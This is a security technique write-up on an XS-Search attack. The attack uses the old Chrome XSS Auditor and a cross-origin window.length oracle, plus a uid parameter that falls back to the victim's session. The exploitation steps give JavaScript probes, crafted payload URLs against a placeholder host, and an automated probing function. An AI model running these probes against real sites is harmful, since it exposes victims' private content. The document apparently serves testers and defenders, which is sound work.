# XS-Search via XSS Auditor Window Suppression Oracle

**Severity**: P3 — Private content enumeration via search oracle

## Overview

Search endpoints reflecting query terms into `<script>` blocks trigger XSS Auditor (deprecated Chrome defense), suppressing page render → measurable via `window.length`. Match → blocked page (`window.length === 0`); no match → normal render (`window.length > 0` when app injects iframes on result pages).

Second class: `uid`/`user_id` scoping parameters falling back to authenticated session on invalid input → enumerate any victim's data without knowing their user ID.

XSS Auditor removed Chrome 78 (2019); pattern generalizes to frame count, redirect, `onload`/`onerror` oracles in modern XS-Leaks.

## Indicators

- Search results reflect query or result value into `<script>` block (JSON property, variable assignment)
- Reflected value also in GET parameter → detectable as reflected XSS by auditors
- Page conditionally injects `<iframe>` based on result presence → `window.length` oracle
- `uid`/`user`/`account` param silently falls back to authenticated session on unrecognized value

## Exploitation

### Step 1: ID reflected injection point

```html
<script>
  if (window['_OC_registerHover']) {
    _OC_registerHover({"title":"<SEARCH_TERM_OR_RESULT>"
```

Confirm same value in GET parameter.

### Step 2: Confirm uid fallback

```
https://target.example.com/search?uid=invalid_value_xyz&q=test
```

Results scoped to own session (not error/empty) → fallback confirmed.

### Step 3: Confirm window.length oracle

```javascript
let w1 = window.open('https://target.example.com/search?uid=invalid&q=known_term');
let w2 = window.open('https://target.example.com/search?uid=invalid&q=zzz_nonexistent');
setTimeout(() => {
    console.log('w1.length:', w1.length); // expect > 0
    console.log('w2.length:', w2.length); // expect 0
}, 2000);
```

### Step 4: XSS Auditor payload

```
https://target.example.com/search?uid=invalid&num=1&q=<probe_term>&x=<script>if (window['_OC_registerHover']){_OC_registerHover({"title":"<probe_term>"
```

Match → reflected script matches `x` → Auditor blocks → `window.length === 0`.

### Step 5: Automate binary search

```javascript
async function probe(term) {
    const w = window.open(buildProbeURL(term));
    await sleep(2000);
    const blocked = (w.length === 0);
    w.close();
    return blocked; // true = match
}
```

## Example Requests

**No-match:** `window.length > 0` — page loaded iframes normally.

**Match:** `window.length === 0` — Auditor suppressed page.

**uid fallback:**
```http
GET /search?uid=INVALID_GARBAGE_VALUE&q=test HTTP/1.1
```
200 with user's results → fallback confirmed.

## Validation

1. Log in with known private content
2. From separate session, probe that content's title
3. `window.length === 0` for known title; `window.length > 0` for absent
4. Unauthenticated session → `window.length > 0` → oracle requires active victim session

## Key Takeaways

- Pages conditionally loading iframes based on results create `window.length` oracle (cross-origin-readable)
- Invalid `uid` falling back to session = independent access control bypass
- XSS Auditor deprecated; oracle generalizes: frame count, redirect diff, error/success status, `onload`/`onerror` — all cross-origin-readable state changes caused by content match
